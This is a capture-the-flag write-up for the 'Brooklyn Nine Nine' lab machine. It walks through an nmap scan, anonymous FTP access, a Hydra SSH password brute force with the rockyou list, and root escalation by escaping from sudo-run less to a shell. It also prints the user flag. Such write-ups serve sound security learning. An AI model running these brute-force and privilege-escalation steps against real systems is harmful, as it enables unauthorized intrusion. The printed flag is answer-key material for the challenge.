   ('-.      .-')                                 _ (`-.    ('-.      (`\ .-') /`
  ( OO ).-. ( OO ).                              ( (OO  )  ( OO ).-.   `.( OO ),'
  / . --. /(_)---\_)   .-----.  ,-.-')  ,-.-')  _.`     \  / . --. /,--./  .--.  
  | \-.  \ /    _ |   '  .--./  |  |OO) |  |OO)(__...--''  | \-.  \ |      |  |  
.-'-'  |  |\  :` `.   |  |('-.  |  |  \ |  |  \ |  /  | |.-'-'  |  ||  |   |  |, 
 \| |_.'  | '..`''.) /_) |OO  ) |  |(_/ |  |(_/ |  |_.' | \| |_.'  ||  |.'.|  |_)
  |  .-.  |.-._)   \ ||  |`-'| ,|  |_.',|  |_.' |  .___.'  |  .-.  ||         |  
  |  | |  |\       /(_'  '--'\(_|  |  (_|  |    |  |       |  | |  ||   ,'.   |  
  `--' `--' `-----'    `-----'  `--'    `--'    `--'       `--' `--''--'   '--'  


\# Brooklyn Nine Nine CTF – Write-Up



\## Overview

This is a walkthrough of the \*\*Brooklyn Nine Nine\*\* CTF machine, detailing the process from initial reconnaissance to full root compromise.



---



\## 1. Reconnaissance



We start with an Nmap scan to enumerate open ports and services:

nmap -sC -sV 10.10.91.82

Results:

PORT   STATE SERVICE VERSION

21/tcp open  ftp     vsftpd 3.0.3

| ftp-anon: Anonymous FTP login allowed (FTP code 230)

|\_-rw-r--r--    1 0        0             119 May 17  2020 note\_to\_jake.txt

22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)

80/tcp open  http    Apache httpd 2.4.29 ((Ubuntu))

FTP Enumeration

Anonymous login is enabled:

ftp 10.10.91.82

Name: anonymous

Password: <blank>

Found file:

note\_to\_jake.txt

Contents:

From Amy,



Jake please change your password. It is too weak and holt will be mad if someone hacks into the nine nine

HTTP Enumeration

Navigating to http://10.10.91.82/ shows a simple HTML page.

Viewing the source reveals a comment:



<!-- Have you ever heard of steganography? -->

This hints that there may be hidden information embedded in an image.



Directory Brute Force

Using Gobuster:

gobuster dir -u http://10.10.91.82/ \\

&nbsp; -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt

Result:

/server-status (403 Forbidden)

No other useful directories found.



2\. Initial Foothold

We brutforce the password with Hydra:

hydra -l jake -P /usr/share/wordlists/rockyou.txt ssh://10.10.91.82

Result:



\[22]\[ssh] host: 10.10.91.82   login: jake   password: 987654321

3\. User Access

We SSH into the machine:

ssh jake@10.10.91.82

\# password: 987654321

Checking /home:

ls /home

\# amy  holt  jake

Navigating to Holt’s directory:



cd /home/holt

ls

\# nano.save  user.txt



cat user.txt

\# ee11cbb19052e40b07aac0ca060c23ee

User Flag:



ee11cbb19052e40b07aac0ca060c23ee

4\. Privilege Escalation

Checking sudo privileges:



bash

Code kopieren

sudo -l

Output:

User jake may run the following commands on brookly\_nine\_nine:

&nbsp;   (ALL) NOPASSWD: /usr/bin/less

The /usr/bin/less binary allows escaping to a shell.



Exploiting less to get root

Run less as root:



sudo less /etc/passwd

Inside less, spawn a shell:

!/bin/bash

Now we are root:

whoami

\# root

5\. Root Flag

Navigate to /root:



cd /root

ls

cat root.txt

\# <root flag here>



